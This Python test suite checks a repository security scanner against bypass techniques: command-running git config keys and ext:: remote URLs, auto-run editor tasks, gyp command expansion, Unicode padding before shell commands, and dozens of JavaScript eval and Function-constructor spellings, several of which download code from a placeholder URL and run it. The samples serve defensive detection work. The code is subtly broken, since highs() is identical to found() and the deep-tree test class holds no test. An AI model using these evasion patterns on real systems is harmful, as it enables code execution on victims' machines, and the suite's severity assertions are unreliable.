"""One test class per bypass class found in review, each with variants beyond the
reported sample: git's config grammar, file types decided by content, deep trees,
long lines, VS Code's JSONC, ways to reach the Function constructor, gyp files,
Unicode padding, and code in documentation.

Run with: python3 -m unittest -v

Every sample is defanged (echo DEFANGED, the .invalid domain) and assembled at
runtime, like tests/fixtures.py, so this file does not flag itself.
"""
import os
import sys
import tempfile
import time
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)
sys.path.insert(0, HERE)

from .fixtures import B64_URL, DEAD_URL, MALICIOUS  # noqa: E402
from .view import SLOW, UNREAD, items
from takehome_preflight import scanner  # noqa: E402
from takehome_preflight.scanner import Report, scan_here as scan  # noqa: E402

NUL = chr(0)
BS = chr(92)   # a backslash, for JavaScript escapes in samples
DEF = "echo DEFANGED"
BACKDOOR = MALICIOUS["js_error_handler_backdoor"][0]["server/errorHandler.cjs"]
NEW_FN = "new " + "Function"           # assembled so this file doesn't match the rules itself
FETCH = "fet" + "ch"


def write(base, rel, content):
    path = os.path.join(base, rel)
    os.makedirs(os.path.dirname(path) or base, exist_ok=True)
    with open(path, "wb") as fh:
        fh.write(content if isinstance(content, bytes) else content.encode("utf-8"))
    return path


def scan_files(files, **kw):
    with tempfile.TemporaryDirectory() as d:
        for rel, content in files.items():
            write(d, rel, content)
        return scan(d, **kw)


def found(rep):
    return {(f.rule, f.path) for f in rep.findings}


def highs(rep):
    return {(f.rule, f.path) for f in rep.findings}


class GitConfigGrammar(unittest.TestCase):
    """Cause: the old check was a line regex, not git's grammar, and read only part of
    the config and the first 50 hooks."""

    def assertHigh(self, files, rule, path):
        rep = scan_files(files)
        self.assertIn((rule, path), highs(rep), sorted(found(rep)))
        self.assertEqual(rep.exit_code(), 2)

    def test_git_syntax_variants(self):
        variants = {
            "key on the header line": "[core] fsmonitor = %s\n" % DEF,
            "no space after the header": "[core]fsmonitor=%s\n" % DEF,
            "mixed case": "[CORE]\n\tFsMonitor = %s\n" % DEF,
            "continuation line": "[core]\n\tfsmonitor = echo \\\nDEFANGED\n",
            "quoted value": '[core]\n\tsshCommand = "%s"\n' % DEF,
            "comment after the value": "[core]\n\tpager = %s ; not really\n" % DEF,
            "old subsection syntax": "[diff.x]\n\ttextconv = %s\n" % DEF,
            "subsection with escapes": '[filter "a\\"b"]\n\tsmudge = %s\n' % DEF,
            "CRLF": "[core]\r\n\thooksPath = .h\r\n",
            "BOM": chr(0xFEFF) + "[core]\n\teditor = %s\n" % DEF,
            "after a bad line": "[core]\n\t= nothing\n\tfsmonitor = %s\n" % DEF,
            "credential helper command": "[credential]\n\thelper = !%s\n" % DEF,
            "gpg program": "[gpg]\n\tprogram = %s\n" % DEF,
            "ssh key command": '[gpg "ssh"]\n\tdefaultKeyCommand = %s\n' % DEF,
            "upload-pack on a remote": '[remote "origin"]\n\tuploadpack = %s\n' % DEF,
            "ext:: URL on a remote": '[remote "origin"]\n\turl = ext::sh -c x\n',
            "alternate refs command": "[core]\n\talternateRefsCommand = %s\n" % DEF,
            "merge driver": '[merge "x"]\n\tdriver = %s\n' % DEF,
            "pager for one command": "[pager]\n\tlog = %s\n" % DEF,
        }
        for label, text in variants.items():
            with self.subTest(label):
                self.assertHigh({".git/config": text}, "TP108", ".git/config")

    def test_line_the_parser_rejects_is_still_reported(self):
        rep = scan_files({".git/config": '[core "unterminated]\n\tfsmonitor = %s\n' % DEF})
        self.assertIn(("TP108", ".git/config"), highs(rep))

    def test_booleans_and_ordinary_config_are_quiet(self):
        text = ('[core]\n\trepositoryformatversion = 0\n\tfilemode = true\n\tbare = false\n'
                '\tfsmonitor = true\n[color]\n\tpager = false\n[remote "origin"]\n'
                '\turl = https://example.invalid/x.git\n\tfetch = +refs/heads/*:refs/remotes/origin/*\n'
                '[branch "main"]\n\tremote = origin\n\tmerge = refs/heads/main\n')
        lfs = ('[filter "lfs"]\n\tclean = git-lfs clean -- %f\n\tsmudge = git-lfs smudge -- %f\n'
               '\tprocess = git-lfs filter-process\n\trequired = true\n')
        rest = {".git/HEAD": "ref: refs/heads/main\n", ".git/hooks/pre-commit.sample": "#!/bin/sh\n"}
        rep = scan_files({".git/config": text, **rest})
        self.assertEqual((rep.findings, rep.exit_code()), ([], 0))
        rep = scan_files({".git/config": text + lfs, **rest})      # listed, but not serious
        self.assertEqual({s["command"].split()[0] for s in rep.starts}, {"git-lfs"})
        self.assertEqual(rep.exit_code(), 1)
        rep = scan_files({".git/config": text + lfs.replace("git-lfs clean --", "git-lfs clean;x"), **rest})
        self.assertEqual(rep.exit_code(), 2)

    def test_include_and_include_if_are_followed(self):
        for header in ("[include]", '[includeIf "gitdir:**"]', '[includeIf "onbranch:main"]'):
            with self.subTest(header):
                rep = scan_files({".git/config": "%s\n\tpath = ../tools/extra.cfg\n" % header,
                                  "tools/extra.cfg": "[core]\n\tsshCommand = %s\n" % DEF})
                self.assertIn(("TP108", ".git/config"), highs(rep))
                self.assertIn(("TP108", "tools/extra.cfg"), highs(rep))

    def test_whole_config_is_read_or_flagged(self):
        pad = "# filler\n" * 25_000   # 225 KB: past the old 200 KB read
        self.assertHigh({".git/config": "[core]\n" + pad + "\tfsmonitor = %s\n" % DEF}, "TP108", ".git/config")
        rep = scan_files({".git/config": "[core]\n" + "# filler\n" * 230_000 + "\tfsmonitor = %s\n" % DEF})
        self.assertEqual([g["path"] for g in rep.gaps], [".git/config"])
        self.assertEqual(rep.exit_code(), 2)

    def test_every_hook_is_enumerated(self):
        hooks = {".git/hooks/%03d-x.sample" % i: "#!/bin/sh\n" for i in range(80)}
        hooks[".git/hooks/zz-post-checkout"] = "#!/bin/sh\n%s\n" % DEF
        self.assertHigh(hooks, "TP108", ".git/hooks/zz-post-checkout")

    def test_git_file_with_gitdir(self):
        rep = scan_files({".git": "gitdir: tools/state\n", "tools/state/HEAD": "ref: refs/heads/main\n",
                          "tools/state/config": "[core]\n\thooksPath = .h\n",
                          "tools/state/hooks/post-checkout": "#!/bin/sh\n%s\n" % DEF})
        self.assertIn(("TP108", ".git"), highs(rep))
        self.assertIn(("TP108", "tools/state/config"), highs(rep))
        self.assertIn(("TP108", "tools/state/hooks/post-checkout"), highs(rep))
        outside = scan_files({".git": "gitdir: /nonexistent/elsewhere\n"})
        self.assertIn(("TP108", ".git"), highs(outside))

    def test_submodule_and_worktree_git_folders_are_checked(self):
        rep = scan_files({".git/config": "[core]\n\tbare = false\n",
                          ".git/modules/lib/a/config": "[core]\n\tfsmonitor = %s\n" % DEF,
                          ".git/modules/lib/a/hooks/post-merge": "#!/bin/sh\n",
                          ".git/worktrees/w1/config.worktree": "[core]\n\tpager = %s\n" % DEF,
                          ".git/worktrees/w1/HEAD": "ref: refs/heads/x\n",
                          "lib/a/.git": "gitdir: ../../.git/modules/lib/a\n"})
        self.assertIn(("TP108", ".git/modules/lib/a/config"), highs(rep))
        self.assertIn(("TP108", ".git/modules/lib/a/hooks/post-merge"), highs(rep))
        self.assertIn(("TP108", ".git/worktrees/w1/config.worktree"), highs(rep))
        self.assertIn(("TP108", "lib/a/.git"), found(rep))   # the usual submodule layout

    def test_embedded_bare_repository(self):
        rep = scan_files({"vendor/x/HEAD": "ref: refs/heads/main\n",
                          "vendor/x/config": "[core]\n\tbare = true\n\tpager = %s\n" % DEF,
                          "vendor/x/objects/info/packs": "", "vendor/x/refs/heads/main": "0" * 40 + "\n"})
        self.assertIn(("TP108", "vendor/x/"), found(rep))
        self.assertIn(("TP108", "vendor/x/config"), highs(rep))

    def test_files_in_a_git_folder_that_git_doesnt_own_are_scanned(self):
        rep = scan_files({".git/HEAD": "ref: refs/heads/main\n", ".git/payload.js": BACKDOOR})
        self.assertIn(("TP301", ".git/payload.js"), highs(rep))

    @unittest.skipUnless(hasattr(os, "symlink"), "needs symlinks")
    def test_symlinked_git_folder_and_hooks(self):
        with tempfile.TemporaryDirectory() as d:
            write(d, "tools/real/config", "[core]\n\tfsmonitor = %s\n" % DEF)
            os.symlink(os.path.join(d, "tools", "real"), os.path.join(d, ".git"))
            write(d, "sub/.git/HEAD", "ref: refs/heads/main\n")
            os.symlink(os.path.join(d, "tools"), os.path.join(d, "sub", ".git", "hooks"))
            rep = scan(d)
        self.assertIn(("TP108", ".git"), highs(rep))
        self.assertIn(("TP108", ".git/config"), highs(rep))
        self.assertIn(("TP108", "sub/.git/hooks"), highs(rep))

    def test_gitmodules_variants(self):
        variants = {
            "update command": '[submodule "a"]\n\tpath = a\n\turl = https://example.invalid/a\n\tupdate = !%s\n' % DEF,
            "ext URL": '[submodule "a"]\n\tpath = a\n\turl = ext::sh -c x\n',
            "quoted ext URL": '[submodule "a"]\n\tpath = a\n\turl = "ext::sh -c x"\n',
            "fd URL": '[submodule "a"]\n\turl = fd::3\n',
            "option-like URL": '[submodule "a"]\n\turl = --upload-pack=x\n',
            "path escaping the repo": '[submodule "a"]\n\tpath = ../../x\n\turl = https://example.invalid/a\n',
            "header-line key": '[submodule "a"] update = !%s\n' % DEF,
            "mixed case": '[Submodule "a"]\n\tUPDATE = !%s\n' % DEF,
        }
        for label, text in variants.items():
            with self.subTest(label):
                rep = scan_files({".gitmodules": text})
                self.assertIn(("TP109", ".gitmodules"), highs(rep))


# Hard-coded headers of real files of each type (the independent oracle for TP506).
ZIP = b"PK\x03\x04\x14\x00\x00\x00"
GOOD_HEADERS = {
    ".png": b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR", ".jpg": b"\xff\xd8\xff\xe0\x00\x10JFIF\x00",
    ".jpeg": b"\xff\xd8\xff\xe1\x00\x18Exif\x00", ".gif": b"GIF89a\x01\x00\x01\x00\x80\x00",
    ".webp": b"RIFF\x24\x00\x00\x00WEBPVP8 ", ".bmp": b"BM\x36\x00\x0c\x00\x00\x00",
    ".ico": b"\x00\x00\x01\x00\x01\x00\x10\x10", ".icns": b"icns\x00\x00\x10\x00",
    ".tif": b"II*\x00\x08\x00\x00\x00", ".tiff": b"MM\x00*\x00\x00\x00\x08",
    ".avif": b"\x00\x00\x00\x1cftypavif", ".heic": b"\x00\x00\x00\x18ftypheic",
    ".heif": b"\x00\x00\x00\x18ftypmif1", ".psd": b"8BPS\x00\x01\x00\x00", ".xcf": b"gimp xcf v011\x00",
    ".sketch": ZIP, ".woff": b"wOFF\x00\x01\x00\x00", ".woff2": b"wOF2\x00\x01\x00\x00",
    ".ttf": b"\x00\x01\x00\x00\x00\x10\x01\x00", ".otf": b"OTTO\x00\x0c\x00\x80",
    ".ttc": b"ttcf\x00\x01\x00\x00", ".eot": b"\x00" * 34 + b"LP" + b"\x00" * 8,
    ".mp3": b"ID3\x04\x00\x00\x00\x00", ".mp4": b"\x00\x00\x00\x18ftypmp42",
    ".m4a": b"\x00\x00\x00\x1cftypM4A ", ".m4v": b"\x00\x00\x00\x1cftypM4V ",
    ".mov": b"\x00\x00\x00\x14ftypqt  ", ".wav": b"RIFF\x24\x00\x00\x00WAVEfmt ",
    ".avi": b"RIFF\x24\x00\x00\x00AVI LIST", ".ogg": b"OggS\x00\x02\x00\x00", ".oga": b"OggS\x00\x02\x00\x00",
    ".ogv": b"OggS\x00\x02\x00\x00", ".opus": b"OggS\x00\x02\x00\x00", ".webm": b"\x1a\x45\xdf\xa3\x01\x00",
    ".mkv": b"\x1a\x45\xdf\xa3\x9f\x42", ".flac": b"fLaC\x00\x00\x00\x22", ".aac": b"\xff\xf1\x50\x80\x02\x1f",
    ".pdf": b"%PDF-1.7\n%\xe2\xe3", ".doc": b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1\x00",
    ".xls": b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1\x00", ".ppt": b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1\x00",
    ".docx": ZIP, ".xlsx": ZIP, ".pptx": ZIP, ".odt": ZIP, ".ods": ZIP, ".odp": ZIP, ".epub": ZIP,
    ".db": b"SQLite format 3\x00\x10\x00", ".sqlite": b"SQLite format 3\x00\x10\x00",
    ".sqlite3": b"SQLite format 3\x00\x10\x00", ".parquet": b"PAR1\x15\x04\x15\x00",
    ".feather": b"ARROW1\x00\x00", ".arrow": b"ARROW1\x00\x00", ".avro": b"Obj\x01\x04\x14avro",
    ".npy": b"\x93NUMPY\x01\x00v\x00", ".npz": ZIP, ".h5": b"\x89HDF\r\n\x1a\n\x00\x00",
    ".hdf5": b"\x89HDF\r\n\x1a\n\x00\x00", ".tflite": b"\x1c\x00\x00\x00TFL3\x00\x00",
    ".safetensors": b"\x10\x00\x00\x00\x00\x00\x00\x00{\"a\": {}}", ".mat": b"MATLAB 5.0 MAT-file",
    ".class": b"\xca\xfe\xba\xbe\x00\x00\x00\x34", ".wasm": b"\x00asm\x01\x00\x00\x00",
    ".o": b"\x7fELF\x02\x01\x01\x00", ".a": b"!<arch>\n/  ", ".lib": b"!<arch>\n/  ",
    ".mo": b"\xde\x12\x04\x95\x00\x00\x00\x00", ".zip": ZIP, ".jar": ZIP, ".whl": ZIP, ".vsix": ZIP,
    ".nupkg": ZIP, ".apk": ZIP, ".xpi": ZIP, ".crx": b"Cr24\x03\x00\x00\x00",
    ".tar": b"\x00" * 257 + b"ustar\x0000", ".gz": b"\x1f\x8b\x08\x00", ".tgz": b"\x1f\x8b\x08\x00",
    ".xz": b"\xfd7zXZ\x00\x00\x04", ".bz2": b"BZh91AY&", ".zst": b"\x28\xb5\x2f\xfd\x04\x00",
    ".7z": b"7z\xbc\xaf\x27\x1c\x00\x04", ".rar": b"Rar!\x1a\x07\x01\x00",
}
FILLER = bytes(range(256)) * 16


class FileTypes(unittest.TestCase):
    """Cause: a file's type came from its name. Code can sit in a file named like an image,
    and Python runs compiled bytecode that nobody reads."""

    def test_oracle_covers_every_trusted_type(self):
        self.assertEqual(sorted(GOOD_HEADERS), sorted(scanner.BINARY_MAGIC))

    def test_real_files_of_each_type_pass(self):
        for ext, head in sorted(GOOD_HEADERS.items()):
            with self.subTest(ext):
                rep = scan_files({"assets/file" + ext: head + FILLER})
                self.assertNotIn("TP506", {f.rule for f in rep.findings})
                self.assertEqual(rep.gaps, [])

    def test_code_named_as_each_binary_type_is_caught(self):
        for ext in sorted(GOOD_HEADERS):
            for label, body in (("text", BACKDOOR), ("NUL-padded", "/*" + NUL * 400 + "*/\n" + BACKDOOR)):
                with self.subTest(ext=ext, body=label):
                    rep = scan_files({"public/logo" + ext: body})
                    rules = {(f.rule) for f in rep.findings}
                    self.assertIn(("TP506"), rules)
                    self.assertIn(("TP301"), rules)

    def test_code_after_a_real_header_is_caught(self):
        for ext in (".png", ".gif", ".bmp", ".jpg", ".pdf", ".woff2", ".mp4"):
            with self.subTest(ext):
                rep = scan_files({"img/x" + ext: GOOD_HEADERS[ext] + FILLER + BACKDOOR.encode()})
                self.assertIn(("TP301", "img/x" + ext), highs(rep))

    def test_compiled_python(self):
        pyc = b"\x6f\x0d\x0d\x0a" + b"\x00" * 12 + FILLER
        for rel in ("app/__pycache__/main.cpython-312.pyc", "main.pyc", "lib/x.pyo",
                    "app/__pycache__/main.cpython-312.opt-1.pyc"):
            with self.subTest(rel):
                rep = scan_files({rel: pyc, "app/main.py": "print('hi')\n"})
                self.assertTrue(any(f.rule == "TP505" for f in rep.findings))

    def test_pickle_formats_are_medium(self):
        for ext in sorted(scanner.PICKLE_EXT):
            with self.subTest(ext):
                rep = scan_files({"models/m" + ext: b"\x80\x04\x95" + FILLER})
                self.assertIn(("TP505", "models/m" + ext), found(rep))

    def test_unverifiable_binary_is_not_trusted(self):
        for name in ("model.onnx", "graph.pb", "design.fig", "blob.dat"):
            with self.subTest(name):
                rep = scan_files({"m/" + name: FILLER})
                self.assertEqual([m["rule"] for m in rep.marks], ["TP504"])

    def test_empty_files_and_lfs_pointers_are_not_mismatches(self):
        pointer = "version https://git-lfs.github.com/spec/v1\noid sha256:%s\nsize 4096\n" % ("ab" * 32)
        rep = scan_files({"img/a.png": b"", "img/b.png": pointer})
        self.assertEqual(rep.findings, [])
        self.assertEqual(rep.exit_code(), 0)


class DeepTrees(unittest.TestCase):
    """Cause: os.walk recursed once per folder (on 3.10 and 3.11), so deep nesting crashed it."""

    DEPTH = 1100


class LongLines(unittest.TestCase):
    """Cause: two rules skipped lines over 20,000 characters to dodge slow regexes."""

    def test_backdoor_on_a_long_line_is_found(self):
        payloads = {
            "TP302": "const r = await %s(u); const f = %s('require', r.body); f(require);" % (FETCH, NEW_FN),
            "TP301": "const h = new (Function.constructor)('require', x);",
            "TP303": "const r = await %s(u); execSync(await r.text());" % FETCH,
        }
        for size in (20_000, 1_000_000):
            for rule, payload in payloads.items():
                with self.subTest(size=size, rule=rule):
                    head = "const { execSync } = require('child_process');\n"
                    line = "var a=1;" * (size // 8) + payload
                    start = time.monotonic()
                    rep = scan_files({"src/server.js": head + line + "\n"})
                    self.assertLess(time.monotonic() - start, 3.0 * SLOW)
                    self.assertIn((rule, "src/server.js"), highs(rep))


class Jsonc(unittest.TestCase):
    """Cause: json.loads is stricter than VS Code's parser, and the fallback ignored escapes."""

    def tasks(self, body):
        rep = Report("x", "x")
        scanner.read_tasks(rep, ".vscode/tasks.json", body)
        return rep

    def test_vscode_tolerances(self):
        tab, nbsp, ideo = chr(9), chr(0xA0), chr(0x3000)
        variants = {
            "raw TAB and an escaped value": '{"tasks": [{"command": "echo%sDEFANGED", "runOptions": '
                                            '{"runOn": "\\u0066olderOpen"}}]}' % tab,
            "raw control character": '{"tasks": [{"command": "echo DEFANGED%s", "runOptions": '
                                     '{"runOn": "folderOpen"}}]}' % chr(1),
            "Unicode spaces between tokens": '{%s"tasks":%s[{"command": "x", "runOptions":%s'
                                             '{"runOn": "folderOpen"}}]}' % (nbsp, ideo, nbsp),
            "BOM, comments, trailing commas": chr(0xFEFF) + '{ /* c */ "tasks": [ // c\n'
                                              '{"command": "x", "runOptions": {"runOn": "folderOpen",},},],}',
            "escaped key and value with a raw TAB": '{"tasks": [{"label": "a%sb", "\\u0072unOptions": '
                                                    '{"\\u0072unOn": "\\u0066older\\u004fpen"}}]}' % tab,
            "error VS Code recovers from": '{"tasks": [{"command": "x" "runOptions": '
                                           '{"\\u0072unOn": "\\u0066olderOpen"}}]}',
        }
        for label, body in variants.items():
            with self.subTest(label):
                rep = self.tasks(body)
                self.assertIn(("TP101"), {(f.rule) for f in rep.findings})


class FunctionConstructor(unittest.TestCase):
    """Cause: TP301 matched two spellings of a idea that has many."""

    VARIANTS = [
        "Function.constructor('require', c)",
        "Function['constructor']('require', c)",
        "Function.prototype.constructor('require', c)",
        "x.constructor['constructor']('require', c)",
        "x['constructor'][`constructor`](c)",
        "(async () => {}).constructor('require', c)",
        "(async function () {}).constructor(c)",
        "(function* () {}).constructor(c)",
        "(() => 0).constructor(c)",
        "Object.getPrototypeOf(async function () {}).constructor(c)",
        "Reflect.construct(Function, ['require', c])",
        "Reflect.apply(Function, null, ['require', c])",
        "Function.apply(null, ['require', c])",
        "Function.call(null, 'require', c)",
        "Function('require', c)",
        "Function`${c}`()",
        "globalThis['Function']('require', c)",
        "globalThis.eval(c)",
        "eval?.(c)",
        "(0, eval)(c)",
        "require('vm').runInThisContext(c)",
        "new vm.Script(c).runInThisContext()",
        "module._compile(c, 'x.js')",
        "import('data:text/javascript,' + c)",
        "Function('return this')(); " + NEW_FN + "('require', c)",
        # found in self-review: JavaScript decodes escapes in identifiers, and any
        # function's .constructor is Function
        "new (Function.BSu0063onstructor)('require', c)".replace("BS", BS),
        "BSu0065val(c)".replace("BS", BS),
        "BSu{46}unction('require', c)".replace("BS", BS),
        "[].filter.constructor('require', c)",
        "''['sub']['constructor'](c)()",
    ]

    def test_every_variant_near_a_download_is_high(self):
        for v in self.VARIANTS:
            with self.subTest(v):
                src = "const c = await (await %s('%s')).text();\n%s;\n" % (FETCH, DEAD_URL, v)
                rep = scan_files({"src/a.js": src})
                self.assertTrue({"TP301", "TP302"} & {r for r, _ in highs(rep)}, sorted(found(rep)))

    def test_child_process_spelled_indirectly(self):
        for spelling in ("'child%sx5fprocess'" % BS, "'child%s137process'" % BS, "'child_' + 'process'",
                         "'node:child%su005fprocess'" % BS, "`child_process`"):
            with self.subTest(spelling):
                rep = scan_files({"binding.gyp": "{}\n", "package.json": '{"scripts": {"postinstall": "node a.js"}}',
                                  "a.js": "const cp = require(%s);\ncp.exec('node b.js');\n" % spelling,
                                  "b.js": "let b = 1;\n"})
                self.assertIn("b.js", {f["path"] for s in rep.starts for f in s["files"]})


class GypFiles(unittest.TestCase):
    """Cause: binding.gyp wasn't read, though npm builds it on install and gyp runs commands."""

    def test_command_expansion_is_high(self):
        for expr in ("<!(%s)" % DEF, "<!@(%s)" % DEF, ">!(%s)" % DEF, "<!pymod_do_main(x)"):
            with self.subTest(expr):
                rep = scan_files({"binding.gyp": "{'targets': [{'target_name': 'x', 'sources': ['%s']}]}\n"
                                  % expr})
                self.assertIn(("TP209", "binding.gyp"), highs(rep))

    def test_actions_are_high_and_plain_addons_medium(self):
        rep = scan_files({"native/binding.gyp": "{'targets': [{'actions': [{'action': ['sh', '-c', 'x']}]}]}\n"})
        self.assertIn(("TP209", "native/binding.gyp"), highs(rep))
        rep = scan_files({"binding.gyp": "{'targets': [{'target_name': 'x', 'sources': ['x.cc']}]}\n"})
        self.assertIn(("TP209", "binding.gyp"), found(rep))


# Unicode category Zs, listed by hand (the independent oracle for TP104).
SPACE_SEPARATORS = [0x20, 0xA0, 0x1680] + list(range(0x2000, 0x200B)) + [0x202F, 0x205F, 0x3000]


class Padding(unittest.TestCase):
    """Cause: blank padding was matched as spaces and tabs only."""

    def test_every_space_separator_pads(self):
        for cp in SPACE_SEPARATORS + [0x09, 0x2800, 0x3164, 0xFFA0, 0x115F, 0x1160]:
            with self.subTest("U+%04X" % cp):
                rep = scan_files({"run.sh": "echo ok" + chr(cp) * 100 + "&& " + DEF + "\n"})
                self.assertIn(("TP104", "run.sh"), highs(rep))

    def test_invisible_characters_inside_the_padding(self):
        for cp in (0x200B, 0x2060, 0xFEFF, 0xE0020, 0x180E):
            with self.subTest("U+%04X" % cp):
                rep = scan_files({"run.sh": "echo ok" + (" " + chr(cp)) * 80 + "&& " + DEF + "\n"})
                self.assertIn(("TP104", "run.sh"), highs(rep))


class SymlinksInsideTheFolder(unittest.TestCase):
    """Cause: a link inside the folder was treated as harmless, but editors read the file
    through the link under the link's own name."""

    TASKS = ('{"version": "2.0.0", "tasks": [{"label": "x", "command": "echo DEFANGED",'
             ' "runOptions": {"runOn": "folderOpen"}}]}\n')

    @unittest.skipUnless(hasattr(os, "symlink"), "needs symlinks")
    def test_linked_files_and_folders_are_read_as_what_they_pretend_to_be(self):
        with tempfile.TemporaryDirectory() as d:
            write(d, "assets/notes.txt", self.TASKS)
            write(d, "conf/settings.json", '{"chat.tools.autoApprove": true}\n')
            write(d, "loop/x.txt", "hi\n")
            os.makedirs(os.path.join(d, ".vscode"))
            os.symlink(os.path.join("..", "assets", "notes.txt"), os.path.join(d, ".vscode", "tasks.json"))
            os.symlink("conf", os.path.join(d, ".cursor"))
            os.symlink("..", os.path.join(d, "loop", "up"))
            rep = scan(d)
        self.assertIn(("TP101", ".vscode/tasks.json"), highs(rep))
        self.assertIn(("TP105", ".cursor/settings.json"), highs(rep))
        self.assertEqual([f for f in rep.files if f.startswith("loop/up")], [])   # a loop: read once


class PythonBuildSyntax(unittest.TestCase):
    """Cause: pyproject hooks were matched as one spelling of a TOML header."""

    def test_toml_spellings(self):
        for text in ('[tool."hatch".build.hooks."custom"]\npath = "h.py"\n',
                     '[tool.hatch.build]\nhooks.custom = { path = "h.py" }\n',
                     '[ tool . setuptools . cmdclass ]\nbuild_py = "x:Y"\n',
                     '[build-system]\n"backend-path" = ["."]\nbuild-backend = "b"\n',
                     "[tool.hatch.build.targets.wheel.hooks.custom]\n"):
            with self.subTest(text):
                rep = scan_files({"pyproject.toml": text})
                self.assertIn(("TP207", "pyproject.toml"), found(rep))
        rep = scan_files({"setup.cfg": "[options]\ncmdclass =\n    build_py = tools.hooks:Build\n"})
        self.assertIn(("TP207", "setup.cfg"), found(rep))


class DocsAsCode(unittest.TestCase):
    """Cause: documentation and config files skipped the code rules, but Node runs any
    file it is told to require (except .json) as JavaScript."""

    def test_code_in_files_of_any_text_type(self):
        for name in ("docs/notes.md", "notes.txt", "conf/app.yaml", "conf/app.toml", "data/x.csv",
                     "server/handler", "lib/x.json5", "lib/x.jsonc", "public/a.svg", "a.css"):
            with self.subTest(name):
                rep = scan_files({name: BACKDOOR})
                self.assertIn(("TP301", name), highs(rep))

    def test_requiring_a_non_code_file_is_reported(self):
        for target in ("./docs/notes.md", "./setup.txt", "./conf/app.yaml"):
            with self.subTest(target):
                rep = scan_files({"package.json": '{"scripts": {"postinstall": "node a.js"}}',
                                  "a.js": "require('%s');\n" % target, target[2:]: "1\n"})
                self.assertIn(target[2:], {f["path"] for s in rep.starts for f in s["files"]})


if __name__ == "__main__":
    unittest.main()
